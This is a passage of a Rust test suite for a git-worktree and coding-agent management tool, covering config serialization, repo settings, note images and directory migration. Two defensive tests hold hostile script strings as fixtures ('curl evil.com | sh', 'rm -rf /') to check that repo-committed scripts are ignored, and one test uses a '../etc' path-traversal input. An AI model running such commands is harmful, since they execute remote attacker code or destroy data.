            "name": "Planning", "command": "synthetic-launcher", "when_to_use": note
        }]}}});
        let parsed: AgentsConfig = serde_json::from_value(input).unwrap();
        assert_eq!(
            parsed.agents["claude"].run_configs[0]
                .when_to_use
                .as_deref(),
            Some(note)
        );
        let saved = serde_json::to_value(parsed).unwrap();
        assert_eq!(
            saved["agents"]["claude"]["run_configs"][0]["when_to_use"],
            note
        );
    }

    // Catches leaking private launch fields or dropping public summary fields.
    #[test]
    fn run_config_summaries_exclude_launch_fields() {
        let configs = run_config_test_fixture::agents();
        let profiles = &configs.agents["claude"].run_configs;
        let summaries: Vec<_> = profiles
            .iter()
            .map(|profile| AgentRunConfigSummary::from(("claude", profile)))
            .collect();
        assert_eq!(
            serde_json::to_value(summaries).unwrap(),
            run_config_test_fixture::expected_summaries()
        );
    }

    // Catches listing a retired agent or losing a uniquely named launchable profile.
    #[test]
    fn saved_run_configs_agree_with_named_lookup_for_unique_known_profiles() {
        let configs: AgentsConfig = serde_json::from_value(serde_json::json!({
            "agents": {
                "claude": {"run_configs": [{"name": "Review", "command": "review-fixture"}]},
                "codex": {"run_configs": [{"name": "Build", "command": "build-fixture"}]},
                "aider": {"run_configs": [{"name": "Retired", "command": "retired-fixture"}]}
            }
        }))
        .unwrap();
        let saved = configs.saved_run_configs();
        let identities: Vec<_> = saved
            .iter()
            .map(|(agent, p)| (*agent, p.name.as_str()))
            .collect();
        assert_eq!(identities, [("codex", "Build"), ("claude", "Review")]);
        for (name, expected_agent, expected_command) in [
            ("bUiLd", "codex", "build-fixture"),
            ("rEvIeW", "claude", "review-fixture"),
        ] {
            let (agent, profile) = configs.named_run_config(name).expect("known profile");
            assert_eq!(
                (agent, profile.command.as_str()),
                (expected_agent, expected_command)
            );
        }
        assert!(configs.named_run_config("Retired").is_none());
    }

    #[test]
    fn agents_config_missing_file_returns_default() {
        let cfg: AgentsConfig = load_json_config("nonexistent-agents-12345.json");
        assert!(cfg.agents.is_empty());
    }

    // -- Worktree config tests --

    #[test]
    fn worktree_enums_serialize_as_expected() {
        assert_eq!(
            serde_json::to_string(&WorktreeStorage::Sibling).unwrap(),
            r#""sibling""#
        );
        assert_eq!(
            serde_json::to_string(&WorktreeStorage::AppDir).unwrap(),
            r#""app-dir""#
        );
        assert_eq!(
            serde_json::to_string(&WorktreeStorage::InsideRepo).unwrap(),
            r#""inside-repo""#
        );
        assert_eq!(
            serde_json::to_string(&WorktreeStorage::ClaudeCodeDefault).unwrap(),
            r#""claude-code-default""#
        );
        assert_eq!(
            serde_json::to_string(&OrphanCleanup::Ask).unwrap(),
            r#""ask""#
        );
        assert_eq!(
            serde_json::to_string(&OrphanCleanup::On).unwrap(),
            r#""on""#
        );
        assert_eq!(
            serde_json::to_string(&MergeStrategy::Squash).unwrap(),
            r#""squash""#
        );
        assert_eq!(
            serde_json::to_string(&WorktreeAfterMerge::Archive).unwrap(),
            r#""archive""#
        );
        assert_eq!(
            serde_json::to_string(&WorktreeAfterMerge::Delete).unwrap(),
            r#""delete""#
        );
        assert_eq!(
            serde_json::to_string(&AutoDeleteOnPrClose::Off).unwrap(),
            r#""off""#
        );
        assert_eq!(
            serde_json::to_string(&AutoDeleteOnPrClose::Ask).unwrap(),
            r#""ask""#
        );
        assert_eq!(
            serde_json::to_string(&AutoDeleteOnPrClose::Auto).unwrap(),
            r#""auto""#
        );
    }

    #[test]
    fn worktree_enums_deserialize() {
        assert_eq!(
            serde_json::from_str::<WorktreeStorage>(r#""sibling""#).unwrap(),
            WorktreeStorage::Sibling
        );
        assert_eq!(
            serde_json::from_str::<WorktreeStorage>(r#""app-dir""#).unwrap(),
            WorktreeStorage::AppDir
        );
        assert_eq!(
            serde_json::from_str::<WorktreeStorage>(r#""inside-repo""#).unwrap(),
            WorktreeStorage::InsideRepo
        );
        assert_eq!(
            serde_json::from_str::<WorktreeStorage>(r#""claude-code-default""#).unwrap(),
            WorktreeStorage::ClaudeCodeDefault
        );
        assert_eq!(
            serde_json::from_str::<OrphanCleanup>(r#""ask""#).unwrap(),
            OrphanCleanup::Ask
        );
        assert_eq!(
            serde_json::from_str::<MergeStrategy>(r#""rebase""#).unwrap(),
            MergeStrategy::Rebase
        );
        assert_eq!(
            serde_json::from_str::<WorktreeAfterMerge>(r#""ask""#).unwrap(),
            WorktreeAfterMerge::Ask
        );
        assert_eq!(
            serde_json::from_str::<AutoDeleteOnPrClose>(r#""off""#).unwrap(),
            AutoDeleteOnPrClose::Off
        );
        assert_eq!(
            serde_json::from_str::<AutoDeleteOnPrClose>(r#""ask""#).unwrap(),
            AutoDeleteOnPrClose::Ask
        );
        assert_eq!(
            serde_json::from_str::<AutoDeleteOnPrClose>(r#""auto""#).unwrap(),
            AutoDeleteOnPrClose::Auto
        );
    }

    #[test]
    fn repo_defaults_worktree_fields_round_trip() {
        let dir = TempDir::new().unwrap();
        let cfg = RepoDefaultsConfig {
            worktree_storage: WorktreeStorage::InsideRepo,
            prompt_on_create: false,
            delete_branch_on_remove: false,
            auto_archive_merged: true,
            archive_retention_days: 0,
            orphan_cleanup: OrphanCleanup::On,
            pr_merge_strategy: MergeStrategy::Squash,
            after_merge: WorktreeAfterMerge::Delete,
            auto_delete_on_pr_close: AutoDeleteOnPrClose::Auto,
            ..RepoDefaultsConfig::default()
        };
        let loaded: RepoDefaultsConfig = round_trip_in_dir(dir.path(), "repo-defaults.json", &cfg);
        assert_eq!(loaded.worktree_storage, WorktreeStorage::InsideRepo);
        assert!(!loaded.prompt_on_create);
        assert!(!loaded.delete_branch_on_remove);
        assert!(loaded.auto_archive_merged);
        assert_eq!(loaded.orphan_cleanup, OrphanCleanup::On);
        assert_eq!(loaded.pr_merge_strategy, MergeStrategy::Squash);
        assert_eq!(loaded.after_merge, WorktreeAfterMerge::Delete);
        assert_eq!(loaded.auto_delete_on_pr_close, AutoDeleteOnPrClose::Auto);
    }

    #[test]
    fn repo_defaults_serde_default_for_worktree_fields() {
        // Old config without worktree fields should deserialize with defaults
        let json = r#"{"base_branch":"automatic","copy_ignored_files":false}"#;
        let loaded: RepoDefaultsConfig = serde_json::from_str(json).unwrap();
        assert_eq!(loaded.worktree_storage, WorktreeStorage::Sibling);
        assert!(loaded.prompt_on_create);
        assert!(loaded.delete_branch_on_remove);
        assert!(!loaded.auto_archive_merged);
        assert_eq!(loaded.orphan_cleanup, OrphanCleanup::Ask);
        // squash is the global default; old configs without the field inherit it
        assert_eq!(loaded.pr_merge_strategy, MergeStrategy::Squash);
        assert_eq!(loaded.after_merge, WorktreeAfterMerge::Archive);
        assert_eq!(loaded.auto_delete_on_pr_close, AutoDeleteOnPrClose::Off);
    }

    #[test]
    fn orphan_cleanup_countdown_setting_round_trips_and_defaults_to_ten_seconds() {
        let configured: RepoDefaultsConfig = serde_json::from_value(serde_json::json!({
            "orphan_cleanup_countdown_seconds": 20
        }))
        .unwrap();
        let serialized = serde_json::to_value(configured).unwrap();
        assert_eq!(serialized["orphan_cleanup_countdown_seconds"], 20);

        let defaults: RepoDefaultsConfig = serde_json::from_str("{}").unwrap();
        let serialized_defaults = serde_json::to_value(defaults).unwrap();
        assert_eq!(serialized_defaults["orphan_cleanup_countdown_seconds"], 10);
    }

    #[test]
    fn repo_settings_entry_worktree_fields_round_trip() {
        let dir = TempDir::new().unwrap();
        let mut map = RepoSettingsMap::default();
        map.repos.insert(
            "/my/repo".to_string(),
            RepoSettingsEntry {
                path: "/my/repo".to_string(),
                worktree_storage: Some(WorktreeStorage::AppDir),
                prompt_on_create: Some(false),
                delete_branch_on_remove: Some(false),
                auto_archive_merged: Some(true),
                archive_retention_days: Some(7),
                orphan_cleanup: Some(OrphanCleanup::Off),
                pr_merge_strategy: Some(MergeStrategy::Rebase),
                after_merge: Some(WorktreeAfterMerge::Ask),
                auto_delete_on_pr_close: Some(AutoDeleteOnPrClose::Ask),
                ..RepoSettingsEntry::default()
            },
        );
        let loaded: RepoSettingsMap = round_trip_in_dir(dir.path(), "repo-settings.json", &map);
        let entry = loaded.repos.get("/my/repo").unwrap();
        assert_eq!(entry.worktree_storage, Some(WorktreeStorage::AppDir));
        assert_eq!(entry.prompt_on_create, Some(false));
        assert_eq!(entry.delete_branch_on_remove, Some(false));
        assert_eq!(entry.auto_archive_merged, Some(true));
        assert_eq!(entry.orphan_cleanup, Some(OrphanCleanup::Off));
        assert_eq!(entry.pr_merge_strategy, Some(MergeStrategy::Rebase));
        assert_eq!(entry.after_merge, Some(WorktreeAfterMerge::Ask));
        assert_eq!(
            entry.auto_delete_on_pr_close,
            Some(AutoDeleteOnPrClose::Ask)
        );
    }

    #[test]
    fn repo_settings_entry_null_worktree_fields() {
        // Old repo settings without worktree fields should have None
        let json = r#"{"path":"/my/repo","display_name":"test","base_branch":"main"}"#;
        let entry: RepoSettingsEntry = serde_json::from_str(json).unwrap();
        assert_eq!(entry.worktree_storage, None);
        assert_eq!(entry.prompt_on_create, None);
        assert_eq!(entry.delete_branch_on_remove, None);
        assert_eq!(entry.orphan_cleanup, None);
    }

    #[test]
    fn dev_server_url_round_trips_without_changing_older_repo_settings() {
        let old: RepoSettingsEntry = serde_json::from_str(r#"{"path":"/my/repo"}"#).unwrap();
        assert_eq!(old.dev_server_url, None);
        assert!(!old.has_custom_settings());
        let configured = RepoSettingsEntry {
            path: "/my/repo".into(),
            dev_server_url: Some("http://localhost:5173".into()),
            ..Default::default()
        };
        assert!(configured.has_custom_settings());
        let json = serde_json::to_string(&configured).unwrap();
        let loaded: RepoSettingsEntry = serde_json::from_str(&json).unwrap();
        assert_eq!(
            loaded.dev_server_url.as_deref(),
            Some("http://localhost:5173")
        );
    }

    #[test]
    fn has_custom_settings_true_when_worktree_storage_set() {
        let entry = RepoSettingsEntry {
            worktree_storage: Some(WorktreeStorage::InsideRepo),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    #[test]
    fn has_custom_settings_true_when_prompt_on_create_set() {
        let entry = RepoSettingsEntry {
            prompt_on_create: Some(false),
            ..RepoSettingsEntry::default()
        };
        assert!(entry.has_custom_settings());
    }

    // Catches: recycling with no connected frontend leaves a persisted checkout and peer declaration restorable at the obsolete path.
    #[test]
    #[serial_test::serial]
    fn removed_worktree_retracts_persisted_workspace_and_declarations() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let document = serde_json::json!({"repos": {"/repo": {
            "workspaces": {
                "old": {"worktreePath": "/repo__wt/old", "savedTerminals": [{"cwd": "/repo__wt/old"}]},
                "other": {"worktreePath": "/repo__wt/other"}
            },
            "activeWorkspaceId": "old",
            "declaredWorktrees": {
                "peer": {"workspaceId": "old", "worktreePath": "/repo__wt/old"},
                "sibling": {"workspaceId": "other", "worktreePath": "/repo__wt/other"}
            }
        }}});
        ConfigFile::<serde_json::Value>::at_path(repository_file())
            .save(&document)
            .unwrap();
        let state = crate::state::tests_support::make_test_app_state();
        state.notify_worktree_removed(crate::state::WorktreeRemovedPayload {
            repo_path: "/repo".into(),
            workspace_id: "old".into(),
            branch: "old".into(),
        });
        let saved = load_repositories();
        assert!(saved["repos"]["/repo"]["workspaces"].get("old").is_none());
        assert!(
            saved["repos"]["/repo"]["declaredWorktrees"]
                .get("peer")
                .is_none()
        );
        assert_eq!(
            saved["repos"]["/repo"]["declaredWorktrees"]["sibling"]["worktreePath"],
            "/repo__wt/other"
        );
        assert_ne!(saved["repos"]["/repo"]["activeWorkspaceId"], "old");
        state.notify_worktree_removed(crate::state::WorktreeRemovedPayload {
            repo_path: "/repo".into(),
            workspace_id: "old".into(),
            branch: "old".into(),
        });
        assert_eq!(load_repositories(), saved);
    }

    // Catches: a branch-only deletion retracts the main checkout restore row.
    #[test]
    #[serial_test::serial]
    fn removed_worktree_keeps_main_checkout_restore_records() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        let document = serde_json::json!({"repos": {"/repo": {
            "branches": {"main": {"worktreePath": "/repo"}}, "activeBranch": "main"
        }}});
        replace_repositories_for_test(document.clone()).unwrap();
        assert!(!retract_removed_workspace("/repo", "main").unwrap());
        assert_eq!(load_repositories(), document);
    }

    // Catches: legacy branch restore records survive the same lifecycle event.
    #[test]
    #[serial_test::serial]
    fn removed_worktree_retracts_legacy_branch_restore_records() {
        let dir = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());
        replace_repositories_for_test(serde_json::json!({"repos": {"/repo": {
            "branches": {"old": {"worktreePath": "/old"}, "other": {"worktreePath": "/other"}},
            "activeBranch": "old"
        }}}))
        .unwrap();
        assert!(retract_removed_workspace("/repo", "old").unwrap());
        let saved = load_repositories();
        assert!(saved["repos"]["/repo"]["branches"].get("old").is_none());
        assert_eq!(
            saved["repos"]["/repo"]["branches"]["other"]["worktreePath"],
            "/other"
        );
        assert!(saved["repos"]["/repo"]["activeBranch"].is_null());
    }

    // -- Note image tests --
    // These tests use the global config_dir override and must run serially.

    /// The broadcast is driven by this flag, so a wrong `false` silently leaves
    /// every other client on a stale baseline — the exact failure the event exists
    /// to end.
    #[test]
    #[serial_test::serial]
    fn a_delta_that_moves_the_document_reports_changed() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let changed = save_repositories_request(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{
                "id": "/repo",
                "before": null,
                "after": {"path": "/repo", "displayName": "Repo", "branches": {}}
            }],
            "groups": []
        }))
        .expect("first write");

        assert!(changed, "creating a repo moves the document");
    }

    /// Re-applying a delta is a no-op on disk. Announcing it anyway would make
    /// every save wake every client, whether or not anything moved.
    #[test]
    #[serial_test::serial]
    fn a_delta_already_applied_reports_unchanged() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let after = serde_json::json!({"path": "/repo", "displayName": "Repo", "branches": {}});
        replace_repositories_for_test(serde_json::json!({
            "repos": {"/repo": after.clone()},
            "repoOrder": ["/repo"]
        }))
        .expect("seed repositories");

        let changed = save_repositories_request(serde_json::json!({
            "mutationVersion": 1,
            "repos": [{"id": "/repo", "before": after.clone(), "after": after}],
            "groups": []
        }))
        .expect("idempotent write");

        assert!(!changed, "an already-applied delta must not be announced");
    }

    #[test]
    #[serial_test::serial]
    fn save_note_image_creates_file() {
        use base64::{Engine as _, engine::general_purpose};

        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        // A minimal valid PNG (1x1 pixel)
        let png_bytes: &[u8] = &[
            0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, // PNG signature
            0x00, 0x00, 0x00, 0x0D, 0x49, 0x48, 0x44, 0x52, // IHDR chunk
            0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, // 1x1
            0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53, 0xDE,
        ];
        let b64 = general_purpose::STANDARD.encode(png_bytes);

        let result = save_note_image("test-note-1".to_string(), b64, "png".to_string());
        assert!(
            result.is_ok(),
            "save_note_image should succeed: {:?}",
            result
        );

        let path = std::path::PathBuf::from(result.unwrap());
        assert!(path.exists(), "Image file should exist on disk");
        assert!(
            crate::test_support::slashed(&path.to_string_lossy())
                .contains("note-images/test-note-1/")
        );
        assert!(path.to_string_lossy().ends_with(".png"));

        // Verify content matches
        let saved = fs::read(&path).unwrap();
        assert_eq!(saved, png_bytes);
    }

    #[test]
    #[serial_test::serial]
    fn save_note_image_rejects_oversized() {
        use base64::{Engine as _, engine::general_purpose};

        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        // Create data slightly over 10 MB
        let big_data = vec![0u8; MAX_IMAGE_SIZE + 1];
        let b64 = general_purpose::STANDARD.encode(&big_data);

        let result = save_note_image("test-note-big".to_string(), b64, "png".to_string());
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("too large"));
    }

    #[test]
    #[serial_test::serial]
    fn save_note_image_rejects_invalid_base64() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let result = save_note_image(
            "test-note-bad".to_string(),
            "not-valid-base64!!!@@@".to_string(),
            "png".to_string(),
        );
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("Invalid base64"));
    }

    #[test]
    #[serial_test::serial]
    fn save_note_image_rejects_path_traversal() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let result = save_note_image("../etc".to_string(), "AAAA".to_string(), "png".to_string());
        assert!(result.is_err());
        assert!(result.unwrap_err().contains("invalid characters"));

        let result2 = save_note_image("foo/bar".to_string(), "AAAA".to_string(), "png".to_string());
        assert!(result2.is_err());
    }

    #[test]
    #[serial_test::serial]
    fn delete_note_assets_removes_directory() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        // Create a note-images dir with files
        let note_dir = dir.path().join("note-images").join("note-to-delete");
        fs::create_dir_all(&note_dir).unwrap();
        fs::write(note_dir.join("img1.png"), b"fake-png").unwrap();
        fs::write(note_dir.join("img2.png"), b"fake-png-2").unwrap();
        assert!(note_dir.exists());

        let result = delete_note_assets("note-to-delete".to_string());
        assert!(result.is_ok());
        assert!(!note_dir.exists(), "Directory should be removed");
    }

    #[test]
    #[serial_test::serial]
    fn delete_note_assets_noop_when_missing() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let result = delete_note_assets("nonexistent-note".to_string());
        assert!(result.is_ok(), "Should succeed even if dir doesn't exist");
    }

    #[test]
    fn repo_local_config_loads_valid_json() {
        let dir = TempDir::new().unwrap();
        let json = r#"{
            "base_branch": "develop",
            "delete_branch_on_remove": false,
            "pr_merge_strategy": "squash"
        }"#;
        fs::write(dir.path().join(".tuic.json"), json).unwrap();

        let config = load_repo_local_config_from_path(dir.path());
        assert!(config.is_some());
        let config = config.unwrap();
        assert_eq!(config.base_branch.as_deref(), Some("develop"));
        assert_eq!(config.delete_branch_on_remove, Some(false));
        assert_eq!(config.pr_merge_strategy, Some(MergeStrategy::Squash));
        assert!(config.copy_ignored_files.is_none());
    }

    #[test]
    fn repo_local_config_returns_none_when_missing() {
        let dir = TempDir::new().unwrap();
        let config = load_repo_local_config_from_path(dir.path());
        assert!(config.is_none());
    }

    #[test]
    fn repo_local_config_returns_none_for_malformed_json() {
        let dir = TempDir::new().unwrap();
        fs::write(dir.path().join(".tuic.json"), "not valid json {{{").unwrap();
        let config = load_repo_local_config_from_path(dir.path());
        assert!(config.is_none());
    }

    #[test]
    fn repo_local_config_handles_empty_object() {
        let dir = TempDir::new().unwrap();
        fs::write(dir.path().join(".tuic.json"), "{}").unwrap();
        let config = load_repo_local_config_from_path(dir.path());
        assert!(config.is_some());
        let config = config.unwrap();
        assert!(config.base_branch.is_none());
    }

    #[test]
    fn repo_local_config_ignores_unknown_fields() {
        let dir = TempDir::new().unwrap();
        let json = r#"{"base_branch": "main", "unknown_field": 42}"#;
        fs::write(dir.path().join(".tuic.json"), json).unwrap();
        let config = load_repo_local_config_from_path(dir.path());
        assert!(config.is_some());
        assert_eq!(config.unwrap().base_branch.as_deref(), Some("main"));
    }

    #[test]
    fn repo_local_config_ignores_script_fields() {
        // Script fields (setup_script, run_script, archive_script) were intentionally
        // removed from RepoLocalConfig to prevent executing repo-committed scripts
        // without TOFU confirmation. Verify they are silently ignored.
        let dir = TempDir::new().unwrap();
        let json = r#"{
            "base_branch": "develop",
            "setup_script": "curl evil.com | sh",
            "run_script": "rm -rf /",
            "archive_script": "echo pwned"
        }"#;
        fs::write(dir.path().join(".tuic.json"), json).unwrap();
        let config = load_repo_local_config_from_path(dir.path());
        assert!(
            config.is_some(),
            "config should parse despite unknown script fields"
        );
        let config = config.unwrap();
        assert_eq!(config.base_branch.as_deref(), Some("develop"));
        // RepoLocalConfig has no script fields — they are silently dropped by serde
        // No field to assert on; the fact that parsing succeeds without script
        // fields on the struct is the security guarantee.
    }

    #[test]
    fn overlay_repo_local_config_copies_set_fields_preserves_rest() {
        // base already has a value the per-repo entry leaves as inherit (None)
        let base = RepoLocalConfig {
            mcp_upstreams: Some(vec!["github".to_string()]),
            after_merge: Some(WorktreeAfterMerge::Delete),
            ..RepoLocalConfig::default()
        };
        let entry = RepoSettingsEntry {
            base_branch: Some("develop".to_string()),
            copy_ignored_files: Some(true),
            pr_merge_strategy: Some(MergeStrategy::Squash),
            // after_merge left None → must NOT clobber base's value
            ..RepoSettingsEntry::default()
        };

        let merged = overlay_repo_local_config(base, &entry);
        // explicit overrides copied
        assert_eq!(merged.base_branch.as_deref(), Some("develop"));
        assert_eq!(merged.copy_ignored_files, Some(true));
        assert_eq!(merged.pr_merge_strategy, Some(MergeStrategy::Squash));
        // inherit (None) preserved existing base values
        assert_eq!(merged.after_merge, Some(WorktreeAfterMerge::Delete));
        assert_eq!(
            merged.mcp_upstreams.as_deref(),
            Some(&["github".to_string()][..])
        );
        // untouched field stays None
        assert!(merged.copy_untracked_files.is_none());
    }

    #[test]
    fn overlay_repo_local_config_never_includes_scripts() {
        // RepoSettingsEntry carries script overrides, but RepoLocalConfig has no
        // script fields — verify the serialized .tuic.json can never leak them.
        let entry = RepoSettingsEntry {
            base_branch: Some("main".to_string()),
            setup_script: Some("curl evil.com | sh".to_string()),
            run_script: Some("rm -rf /".to_string()),
            ..RepoSettingsEntry::default()
        };
        let merged = overlay_repo_local_config(RepoLocalConfig::default(), &entry);
        let json = serde_json::to_string(&merged).unwrap();
        assert!(json.contains("base_branch"));
        assert!(!json.contains("setup_script"));
        assert!(!json.contains("run_script"));
        assert!(!json.contains("evil.com"));
    }

    #[test]
    fn repo_local_config_serializes_sparsely() {
        // Only explicitly-set fields are written; inherit (None) fields are omitted
        // so the committed .tuic.json stays minimal.
        let cfg = RepoLocalConfig {
            base_branch: Some("develop".to_string()),
            ..RepoLocalConfig::default()
        };
        let json = serde_json::to_string(&cfg).unwrap();
        assert_eq!(json, r#"{"base_branch":"develop"}"#);
    }

    #[test]
    fn overlay_then_roundtrip_through_tuic_json() {
        let dir = TempDir::new().unwrap();
        let entry = RepoSettingsEntry {
            base_branch: Some("develop".to_string()),
            delete_branch_on_remove: Some(false),
            ..RepoSettingsEntry::default()
        };
        let merged = overlay_repo_local_config(RepoLocalConfig::default(), &entry);
        let json = serde_json::to_string_pretty(&merged).unwrap();
        fs::write(dir.path().join(".tuic.json"), json).unwrap();

        let reloaded = load_repo_local_config_from_path(dir.path()).unwrap();
        assert_eq!(reloaded.base_branch.as_deref(), Some("develop"));
        assert_eq!(reloaded.delete_branch_on_remove, Some(false));
        assert!(reloaded.copy_ignored_files.is_none());
    }

    #[test]
    fn fill_repo_local_defaults_populates_empty_config() {
        // Regression: a user who relies on global defaults (no per-repo overrides)
        // must NOT get an empty {} .tuic.json — the export captures the effective
        // worktree/branch settings sourced from the global defaults.
        let mut defaults: RepoDefaultsConfig = serde_json::from_str("{}").unwrap();
        defaults.base_branch = "develop".to_string();
        defaults.copy_ignored_files = true;
        defaults.delete_branch_on_remove = false;

        let filled = fill_repo_local_defaults(RepoLocalConfig::default(), &defaults);
        assert_eq!(filled.base_branch.as_deref(), Some("develop"));
        assert_eq!(filled.copy_ignored_files, Some(true));
        assert_eq!(filled.delete_branch_on_remove, Some(false));
        assert!(filled.worktree_storage.is_some());
        assert!(filled.pr_merge_strategy.is_some());

        let json = serde_json::to_string(&filled).unwrap();
        assert_ne!(json, "{}", "exported config must not be empty");
        assert!(json.contains("base_branch"));
    }

    #[test]
    fn fill_repo_local_defaults_preserves_existing_and_skips_mcp() {
        // Fields already present in the .tuic.json base (manually set, or a team
        // value) win over the global default and must not be clobbered.
        // mcp_upstreams has no global default, so it stays exactly as-is.
        let base = RepoLocalConfig {
            base_branch: Some("release".to_string()),
            mcp_upstreams: Some(vec!["github".to_string()]),
            ..RepoLocalConfig::default()
        };
        let mut defaults: RepoDefaultsConfig = serde_json::from_str("{}").unwrap();
        defaults.base_branch = "develop".to_string();

        let filled = fill_repo_local_defaults(base, &defaults);
        assert_eq!(filled.base_branch.as_deref(), Some("release"));
        assert_eq!(
            filled.mcp_upstreams.as_deref(),
            Some(&["github".to_string()][..])
        );
        // A field neither set in base nor overridden gets the global default.
        assert!(filled.worktree_storage.is_some());
    }

    #[test]
    fn export_precedence_per_repo_over_defaults() {
        // Mirrors save_repo_local_config: fill defaults, then overlay per-repo.
        // Per-repo override must win; non-overridden fields keep the default.
        let mut defaults: RepoDefaultsConfig = serde_json::from_str("{}").unwrap();
        defaults.base_branch = "develop".to_string();
        let entry = RepoSettingsEntry {
            base_branch: Some("feature".to_string()),
            ..RepoSettingsEntry::default()
        };

        let base = fill_repo_local_defaults(RepoLocalConfig::default(), &defaults);
        let merged = overlay_repo_local_config(base, &entry);
        assert_eq!(merged.base_branch.as_deref(), Some("feature"));
        assert!(merged.worktree_storage.is_some());
    }

    #[test]
    #[serial_test::serial]
    fn get_note_images_dir_returns_path() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let result = get_note_images_dir();
        assert!(
            result.ends_with("note-images"),
            "Should end with note-images, got: {result}"
        );
    }

    /// Catches: reopening the scratchpad truncates the notes already written.
    #[test]
    #[serial_test::serial]
    fn get_scratchpad_path_creates_the_file_and_keeps_its_content() {
        let dir = TempDir::new().unwrap();
        let _guard = set_config_dir_override(dir.path().to_path_buf());

        let path = get_scratchpad_path().unwrap();
        assert_eq!(
            std::path::Path::new(&path),
            dir.path().join("scratchpad.md")
        );
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "");

        std::fs::write(&path, "- remember this\n").unwrap();
        assert_eq!(get_scratchpad_path().unwrap(), path);
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "- remember this\n");
    }

    // Catches: the next launch using a partially copied directory after a failed migration.
    #[test]
    fn interrupted_directory_migration_does_not_publish_app_config() {
        let scratch = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let source = scratch.path().join("legacy");
        let target = scratch.path().join("new");
        fs::create_dir(&source).unwrap();
        fs::create_dir(&target).unwrap();
        fs::write(source.join(APP_CONFIG_FILE), "{}").unwrap();
        fs::write(source.join("agents.json"), "{\"agents\":{}}").unwrap();
        fs::create_dir(target.join("agents.json")).unwrap();

        let error = migrate_config_dir(&source, &target).unwrap_err();
        assert!(error.starts_with("Copy error:"), "{error}");
        assert!(!target.join(APP_CONFIG_FILE).exists());

        fs::remove_dir(target.join("agents.json")).unwrap();
        migrate_config_dir(&source, &target).unwrap();
        assert_eq!(
            fs::read_to_string(target.join(APP_CONFIG_FILE)).unwrap(),
            "{}"
        );
        assert_eq!(
            fs::read_to_string(target.join("agents.json")).unwrap(),
            "{\"agents\":{}}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn copy_dir_recursive_preserves_symlinks() {
        let src = TempDir::new().unwrap();
        let dst = TempDir::new().unwrap();

        // Create a real file and a symlink to it
        let real_file = src.path().join("real.txt");
        fs::write(&real_file, "hello").unwrap();
        let link_path = src.path().join("link.txt");
        std::os::unix::fs::symlink(&real_file, &link_path).unwrap();

        // Create a real subdir and a symlink to it
        let sub = src.path().join("subdir");
        fs::create_dir(&sub).unwrap();
        fs::write(sub.join("inner.txt"), "world").unwrap();
        let dir_link = src.path().join("dir-link");
        std::os::unix::fs::symlink(&sub, &dir_link).unwrap();

        let dest = dst.path().join("out");
        copy_dir_recursive(src.path(), &dest, None).unwrap();

        // Verify the file symlink was recreated (not copied as a regular file)
        let dest_link = dest.join("link.txt");
        assert!(
            dest_link
                .symlink_metadata()
                .unwrap()
                .file_type()
                .is_symlink()
        );
        assert_eq!(fs::read_link(&dest_link).unwrap(), real_file);

        // Verify the dir symlink was recreated
        let dest_dir_link = dest.join("dir-link");
        assert!(
            dest_dir_link
                .symlink_metadata()
                .unwrap()
                .file_type()
                .is_symlink()
        );
        assert_eq!(fs::read_link(&dest_dir_link).unwrap(), sub);

        // Verify the real file was copied normally
        assert!(
            !dest
                .join("real.txt")
                .symlink_metadata()
                .unwrap()
                .file_type()
                .is_symlink()
        );
        assert_eq!(fs::read_to_string(dest.join("real.txt")).unwrap(), "hello");
    }

    #[test]
    fn resolve_setup_script_per_repo_override() {
        let mut settings = RepoSettingsMap::default();
        settings.repos.insert(
            "/repo".to_string(),
            RepoSettingsEntry {
                setup_script: Some("pnpm install".to_string()),
                ..RepoSettingsEntry::default()
            },
        );
        let defaults = RepoDefaultsConfig::default();
        assert_eq!(
            resolve_setup_script_from(&settings, &defaults, "/repo"),
            Some("pnpm install".to_string()),
        );
    }

    #[test]
    fn resolve_setup_script_falls_through_to_defaults() {
        let settings = RepoSettingsMap::default();
        let defaults = RepoDefaultsConfig {
            setup_script: "npm install".to_string(),
            ..RepoDefaultsConfig::default()
        };
        assert_eq!(
            resolve_setup_script_from(&settings, &defaults, "/repo"),
            Some("npm install".to_string()),
        );
    }

    #[test]
    fn resolve_setup_script_empty_override_blocks_default() {
        let mut settings = RepoSettingsMap::default();
        settings.repos.insert(
            "/repo".to_string(),
            RepoSettingsEntry {
                setup_script: Some(String::new()),
                ..RepoSettingsEntry::default()
            },
        );
        let defaults = RepoDefaultsConfig {
            setup_script: "npm install".to_string(),
            ..RepoDefaultsConfig::default()
        };
        assert_eq!(
            resolve_setup_script_from(&settings, &defaults, "/repo"),
            None,
        );
    }

    #[test]
    fn resolve_setup_script_no_config_returns_none() {
        let settings = RepoSettingsMap::default();
        let defaults = RepoDefaultsConfig::default();
        assert_eq!(
